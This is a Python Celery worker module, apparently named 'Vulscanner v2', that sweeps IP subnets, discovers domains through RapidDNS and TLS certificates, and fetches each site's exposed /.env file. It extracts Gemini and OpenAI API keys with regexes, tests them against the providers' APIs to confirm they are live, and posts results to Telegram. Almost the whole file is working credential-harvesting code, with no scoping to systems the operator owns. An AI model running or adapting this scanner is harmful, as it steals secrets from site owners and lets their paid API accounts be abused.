from __future__ import annotations

import asyncio
import ipaddress
import logging
import os
import re
import socket
import ssl
import urllib.parse
from typing import Any

import aiohttp
from OpenSSL import crypto

try:
    from bs4 import BeautifulSoup  # type: ignore
except Exception:  # pragma: no cover
    BeautifulSoup = None  # type: ignore

from celery_config import app
from notifications import send_telegram_message_async, telegram_is_enabled

LOGGER = logging.getLogger(__name__)

GEMINI_REGEX = re.compile(r"AIza[0-9A-Za-z-_]{35}")
OPENAI_REGEX = re.compile(r"sk-[a-zA-Z0-9]{32,}")

OPENAI_MODELS_URL = os.getenv("OPENAI_MODELS_URL", "https://api.openai.com/v1/models")

MAX_CONCURRENCY = int(os.getenv("MAX_CONCURRENCY", "300"))
SSL_CONNECT_TIMEOUT = float(os.getenv("SSL_CONNECT_TIMEOUT", "3"))
HTTP_TIMEOUT_TOTAL = float(os.getenv("HTTP_TIMEOUT_TOTAL", "5"))
MAX_HOSTS_PER_TASK = int(os.getenv("MAX_HOSTS_PER_TASK", "4096"))
VERIFY_HTTP_TLS = os.getenv("VERIFY_HTTP_TLS", "false").lower() == "true"
ACCOUNT_NAME = os.getenv("ACCOUNT_NAME", "Unknown Account") 

RAPIDDNS_ENABLED = os.getenv("RAPIDDNS_ENABLED", "true").lower() == "true"
RAPIDDNS_TIMEOUT_TOTAL = float(os.getenv("RAPIDDNS_TIMEOUT_TOTAL", "20"))
RAPIDDNS_MAX_DOMAINS = int(os.getenv("RAPIDDNS_MAX_DOMAINS", "20000"))

# If true, only extract domains from RapidDNS and skip SSL scraping + any leak/key checks.
RAPIDDNS_ONLY = os.getenv("RAPIDDNS_ONLY", "true").lower() == "true"

PTR_LOOKUP_ENABLED = os.getenv("PTR_LOOKUP_ENABLED", "false").lower() == "true"
HTTP_REDIRECT_ENABLED = os.getenv("HTTP_REDIRECT_ENABLED", "false").lower() == "true"
HTTP_REDIRECT_TIMEOUT_TOTAL = float(os.getenv("HTTP_REDIRECT_TIMEOUT_TOTAL", "6"))

# Match hostnames with a real TLD (alpha or punycode) to avoid false positives
# from SVG/CSS numeric tokens like "0.3" or "0.1.2".
def _extract_domains_from_rapiddns_response(body: str) -> set[str]:
    """Extract domains from RapidDNS HTML response.

    Parses the results table (id="table") for accuracy.
    """

    html = body or ""
    if BeautifulSoup is None:
        LOGGER.warning("RapidDNS parsing requires beautifulsoup4; domains will be empty")
        return set()

    try:
        soup = BeautifulSoup(html, "html.parser")
        table = soup.find("table", id="table")
        if table is None:
            return set()

        domains: set[str] = set()
        rows = table.find_all("tr")
        for row in rows[1:]:  # skip header
            cols = row.find_all("td")
            if len(cols) >= 1:
                domain = cols[0].get_text(strip=True).lower()
                if domain.startswith("*."):
                    domain = domain[2:]
                # minimal validation: must look like a hostname
                if domain and "." in domain and " " not in domain and "/" not in domain:
                    domains.add(domain)
        return domains
    except Exception as exc:
        LOGGER.debug("RapidDNS BeautifulSoup parse failed: %s", exc)
        return set()


def _mask_key(key: str, keep: int = 4) -> str:
    if len(key) <= keep:
        return key
    return f"***{key[-keep:]}"


class ProHunter:
    def __init__(self) -> None:
        self.sem = asyncio.Semaphore(MAX_CONCURRENCY)
        self.timeout = aiohttp.ClientTimeout(total=HTTP_TIMEOUT_TOTAL)
        self.rapiddns_timeout = aiohttp.ClientTimeout(total=RAPIDDNS_TIMEOUT_TOTAL)
        self.http_redirect_timeout = aiohttp.ClientTimeout(total=HTTP_REDIRECT_TIMEOUT_TOTAL)

    async def get_ptr_domain(self, ip: str) -> set[str]:
        if not PTR_LOOKUP_ENABLED:
            return set()

        loop = asyncio.get_running_loop()

        def _lookup() -> set[str]:
            try:
                hostname, _aliases, _addrs = socket.gethostbyaddr(ip)
                return {hostname.lower()} if hostname else set()
            except OSError:
                return set()

        try:
            return await loop.run_in_executor(None, _lookup)
        except Exception as exc:
            LOGGER.debug("PTR lookup failed for %s: %s", ip, exc)
            return set()

    async def get_domain_from_http_redirect(self, session: aiohttp.ClientSession, ip: str) -> set[str]:
        if not HTTP_REDIRECT_ENABLED:
            return set()

        domains: set[str] = set()
        # Try both schemes; follow redirects and take the final hostname.
        for scheme in ("http", "https"):
            url = f"{scheme}://{ip}"
            try:
                async with session.get(
                    url,
                    timeout=self.http_redirect_timeout,
                    allow_redirects=True,
                    ssl=False,
                ) as resp:
                    final = str(resp.url)
                    parsed = urllib.parse.urlparse(final)
                    host = (parsed.hostname or "").lower()
                    if host and host != ip:
                        domains.add(host)
            except (aiohttp.ClientError, asyncio.TimeoutError, ValueError) as exc:
                LOGGER.debug("HTTP redirect probe failed for %s (%s): %s", ip, scheme, exc)
        return domains

    async def get_domains_from_rapiddns(self, session: aiohttp.ClientSession, cidr: str) -> set[str]:
        if not RAPIDDNS_ENABLED:
            return set()

        # RapidDNS supports the CIDR slash in the path (canonical format is /s/1.2.3.0/24).
        # We keep '/' safe so we don't break their routing.
        encoded = urllib.parse.quote(cidr, safe="/")
        url = f"https://rapiddns.io/s/{encoded}?full=1&down=1#result"
        try:
            headers = {
                "User-Agent": (
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/120.0 Safari/537.36"
                ),
                # Avoid brotli (br) responses unless brotli support is installed.
                "Accept-Encoding": "gzip, deflate",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
            }
            async with session.get(url, headers=headers, timeout=self.rapiddns_timeout) as resp:
                if resp.status != 200:
                    LOGGER.debug("RapidDNS returned %s for %s", resp.status, cidr)
                    return set()
                body = await resp.text(errors="ignore")
        except (aiohttp.ClientError, asyncio.TimeoutError) as exc:
            LOGGER.debug("RapidDNS fetch failed for %s: %s", cidr, exc)
            return set()

        domains = _extract_domains_from_rapiddns_response(body)
        if RAPIDDNS_MAX_DOMAINS > 0 and len(domains) > RAPIDDNS_MAX_DOMAINS:
            # deterministic truncation for repeatability
            return set(sorted(domains)[:RAPIDDNS_MAX_DOMAINS])
        return domains

    async def get_domains_from_ssl(self, ip: str) -> set[str]:
        domains: set[str] = set()
        async with self.sem:
            writer: asyncio.StreamWriter | None = None
            try:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE

                _reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(ip, 443, ssl=ctx),
                    timeout=SSL_CONNECT_TIMEOUT,
                )
                cert_bin = writer.get_extra_info("peercert", binary_form=True)
                if not cert_bin:
                    return domains

                cert = crypto.load_certificate(crypto.FILETYPE_ASN1, cert_bin)
                subject = cert.get_subject()
                cn = getattr(subject, "CN", None)
                if cn:
                    domains.add(cn.lower())

                for i in range(cert.get_extension_count()):
                    ext = cert.get_extension(i)
                    if ext.get_short_name() == b"subjectAltName":
                        san_matches = re.findall(r"DNS:([^, ]+)", str(ext))
                        domains.update(match.lower() for match in san_matches if match)

            except (asyncio.TimeoutError, OSError, ssl.SSLError, crypto.Error, ValueError) as exc:
                LOGGER.debug("SSL domain scrape failed for %s: %s", ip, exc)
            finally:
                if writer is not None:
                    writer.close()
                    await writer.wait_closed()

        return domains

    async def check_leak(self, session: aiohttp.ClientSession, domain: str) -> dict[str, Any] | None:
        url = f"https://{domain}/.env"
        try:
            async with session.get(url, timeout=self.timeout, allow_redirects=False) as resp:
                if resp.status != 200:
                    return None

                content = await resp.text(errors="ignore")
                gemini = GEMINI_REGEX.findall(content)
                openai = OPENAI_REGEX.findall(content)
                if not gemini and not openai:
                    return None
                return {"gemini": gemini, "openai": openai, "url": url}
        except (aiohttp.ClientError, asyncio.TimeoutError) as exc:
            LOGGER.debug("Leak check failed for %s: %s", domain, exc)
            return None

    async def validate_gemini(self, session: aiohttp.ClientSession, key: str) -> dict[str, Any] | None:
        url = f"https://generativelanguage.googleapis.com/v1beta/models?key={key}"
        try:
            async with session.get(url, timeout=self.timeout) as resp:
                if resp.status != 200:
                    return None
                data = await resp.json(content_type=None)
                models = [m.get("name", "") for m in data.get("models", []) if isinstance(m, dict)]
                return {"key": key, "status": "LIVE", "models": [m for m in models if m]}
        except (aiohttp.ClientError, asyncio.TimeoutError, ValueError, TypeError) as exc:
            LOGGER.debug("Gemini validation failed: %s", exc)
            return None

    async def validate_openai(self, session: aiohttp.ClientSession, key: str) -> dict[str, Any] | None:
        headers = {"Authorization": f"Bearer {key}"}
        try:
            async with session.get(OPENAI_MODELS_URL, headers=headers, timeout=self.timeout) as resp:
                if resp.status != 200:
                    return None
                data = await resp.json(content_type=None)
                # Data is typically {"object": "list", "data": [...models...]}
                model_ids: list[str] = []
                for item in data.get("data", []) if isinstance(data, dict) else []:
                    if isinstance(item, dict) and isinstance(item.get("id"), str):
                        model_ids.append(item["id"])
                return {"key": key, "status": "LIVE", "models": model_ids[:20]}
        except (aiohttp.ClientError, asyncio.TimeoutError, ValueError, TypeError) as exc:
            LOGGER.debug("OpenAI validation failed: %s", exc)
            return None


def _limited_hosts(network: ipaddress._BaseNetwork, max_hosts: int) -> list[str]:
    hosts: list[str] = []
    for idx, host in enumerate(network.hosts()):
        if idx >= max_hosts:
            break
        hosts.append(str(host))
    return hosts


async def process_subnet_async(subnet_str: str) -> list[dict[str, Any]] | list[str] | str:
    try:
        network = ipaddress.ip_network(subnet_str, strict=False)
    except ValueError:
        LOGGER.warning("Invalid subnet received: %s", subnet_str)
        return "Invalid subnet"

    hunter = ProHunter()

    # RapidDNS-only mode: return domains without touching any hosts.
    if RAPIDDNS_ONLY:
        connector = aiohttp.TCPConnector(ssl=VERIFY_HTTP_TLS)
        async with aiohttp.ClientSession(connector=connector) as session:
            domains = await hunter.get_domains_from_rapiddns(session, subnet_str)
        domains_list = sorted(domains)
        LOGGER.info("Subnet %s (RapidDNS-only): domains discovered=%d", subnet_str, len(domains_list))
        return domains_list if domains_list else "No domains found"

    hosts = _limited_hosts(network, MAX_HOSTS_PER_TASK)
    if not hosts:
        return "No hosts in subnet"

    connector = aiohttp.TCPConnector(ssl=VERIFY_HTTP_TLS)
    all_domains: set[str] = set()

    # Pull RapidDNS domains once per subnet.
    async with aiohttp.ClientSession(connector=connector) as session:
        rapiddns_task = asyncio.create_task(hunter.get_domains_from_rapiddns(session, subnet_str))

        if not RAPIDDNS_ONLY:
            ssl_tasks = [asyncio.create_task(hunter.get_domains_from_ssl(ip)) for ip in hosts]
            ptr_tasks = [asyncio.create_task(hunter.get_ptr_domain(ip)) for ip in hosts]
            ssl_results = await asyncio.gather(*ssl_tasks, return_exceptions=True)
            ptr_results = await asyncio.gather(*ptr_tasks, return_exceptions=True)

            for result in ssl_results:
                if isinstance(result, set):
                    all_domains.update(result)
            for result in ptr_results:
                if isinstance(result, set):
                    all_domains.update(result)

            # HTTP redirect probing needs an HTTP session.
            if HTTP_REDIRECT_ENABLED:
                redirect_tasks = [asyncio.create_task(hunter.get_domain_from_http_redirect(session, ip)) for ip in hosts]
                redirect_results = await asyncio.gather(*redirect_tasks, return_exceptions=True)
                for result in redirect_results:
                    if isinstance(result, set):
                        all_domains.update(result)

        rapiddns_result = await rapiddns_task
        if isinstance(rapiddns_result, set):
            all_domains.update(rapiddns_result)

    LOGGER.info("Subnet %s: domains discovered=%d", subnet_str, len(all_domains))

    if not all_domains:
        return "No domains found"

    # If you're only extracting domains (no leak/key hunting), return domains here.
    if RAPIDDNS_ONLY:
        return sorted(all_domains)
    found_data: list[dict[str, Any]] = []

    leaks_hit = 0
    gemini_extracted = 0
    openai_extracted = 0
    validations_attempted = 0

    async with aiohttp.ClientSession(connector=connector) as session:
        leak_tasks = [asyncio.create_task(hunter.check_leak(session, d)) for d in all_domains]
        leaks = await asyncio.gather(*leak_tasks, return_exceptions=True)

        gemini_keys: set[str] = set()
        openai_keys: set[str] = set()
        for leak in leaks:
            if isinstance(leak, dict):
                leaks_hit += 1
                gemini_keys.update(leak.get("gemini", []))
                openai_keys.update(leak.get("openai", []))

        gemini_extracted = len(gemini_keys)
        openai_extracted = len(openai_keys)

        if not gemini_keys and not openai_keys:
            LOGGER.info(
                "Subnet %s: leak_hits=%d, gemini_keys=%d, openai_keys=%d, validated=0",
                subnet_str,
                leaks_hit,
                gemini_extracted,
                openai_extracted,
            )
            return found_data

        validation_tasks: list[asyncio.Task[dict[str, Any] | None]] = []
        validation_tasks.extend(asyncio.create_task(hunter.validate_gemini(session, key)) for key in gemini_keys)
        validation_tasks.extend(asyncio.create_task(hunter.validate_openai(session, key)) for key in openai_keys)
        validations_attempted = len(validation_tasks)
        validations = await asyncio.gather(*validation_tasks, return_exceptions=True)
        for val in validations:
            if isinstance(val, dict):
                # add provider field based on key prefix for downstream reporting
                provider = "openai" if str(val.get("key", "")).startswith("sk-") else "gemini"
                val.setdefault("provider", provider)
                found_data.append(val)

    gemini_live = sum(1 for item in found_data if isinstance(item, dict) and item.get("provider") == "gemini")
    openai_live = sum(1 for item in found_data if isinstance(item, dict) and item.get("provider") == "openai")
    LOGGER.info(
        "Subnet %s: leak_hits=%d, gemini_keys=%d, openai_keys=%d, validations=%d, validated=%d (gemini=%d, openai=%d)",
        subnet_str,
        leaks_hit,
        gemini_extracted,
        openai_extracted,
        validations_attempted,
        len(found_data),
        gemini_live,
        openai_live,
    )

    if found_data and telegram_is_enabled():
        masked_keys = [_mask_key(str(item.get("key", ""))) for item in found_data if isinstance(item, dict)]
        #preview = ", ".join(masked_keys[:5])
        all_keys_str = "\n".join(masked_keys)

        #if len(masked_keys) > 5:
            #preview = f"{preview}, ..."

        # gemini_live/openai_live computed above for logging
        #msg = (
        #    "Vulscanner v2 finding\n"
         #   f"Subnet: {subnet_str}\n"
          #  f"Domains checked: {len(all_domains)}\n"
         #   f"Validated Gemini keys: {gemini_live}\n"
         #   f"Validated OpenAI keys: {openai_live}\n"
          #  f"<b>All Validated Keys:</b>\n{all_keys_str or 'n/a'}"
            #f"Key preview: {preview or 'n/a'}"

        #)
        # await send_telegram_message_async(msg)
        # 2. Send the initial Summary Header
        header_msg = (
            "<b>Vulscanner v2 finding</b>\n"
            f"Subnet: {subnet_str}\n"
            f"Domains checked: {len(all_domains)}\n"
            f"Validated Gemini keys: {gemini_live}\n"
            f"Validated OpenAI keys: {openai_live}\n"
            f"Account: {ACCOUNT_NAME}\n"
            "--------------------------"
        )
        await send_telegram_message_async(header_msg)

        # 3. Chunk and send keys in batches of 5
        # This loop takes slices: [0:5], [5:10], [10:15], etc.
        for i in range(0, len(masked_keys), 5):
            batch = masked_keys[i : i + 5]
            batch_str = "\n".join(batch)
            
            msg = (
                f"<b>Validated Keys (Batch {i//5 + 1}):</b>\n"
                f"{batch_str}"
            )
            await send_telegram_message_async(msg)

            if len(masked_keys) > 5:
                await asyncio.sleep(1)  # slight delay between batches to improve readability

    return found_data


@app.task(name="tasks.process_subnet")
def process_subnet(subnet_str: str) -> list[dict[str, Any]] | list[str] | str:
    try:
        return asyncio.run(process_subnet_async(subnet_str))
    except RuntimeError:
        # Fallback for environments that already have an active event loop.
        loop = asyncio.new_event_loop()
        try:
            return loop.run_until_complete(process_subnet_async(subnet_str))
        finally:
            loop.close()


@app.task(name="tasks.extract_domains_rapiddns")
def extract_domains_rapiddns(subnet_str: str) -> list[str] | str:
    """Return domains from RapidDNS for a CIDR (no SSL scraping, no leak checks)."""
    async def _run() -> list[str] | str:
        hunter = ProHunter()
        connector = aiohttp.TCPConnector(ssl=VERIFY_HTTP_TLS)
        async with aiohttp.ClientSession(connector=connector) as session:
            domains = await hunter.get_domains_from_rapiddns(session, subnet_str)
        domains_list = sorted(domains)
        LOGGER.info("Subnet %s (RapidDNS task): domains discovered=%d", subnet_str, len(domains_list))
        return domains_list if domains_list else "No domains found"

    try:
        return asyncio.run(_run())
    except RuntimeError:
        loop = asyncio.new_event_loop()
        try:
            return loop.run_until_complete(_run())
        finally:
            loop.close()


if __name__ == "__main__":
    logging.basicConfig(
        level=os.getenv("LOG_LEVEL", "INFO"),
        format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    )
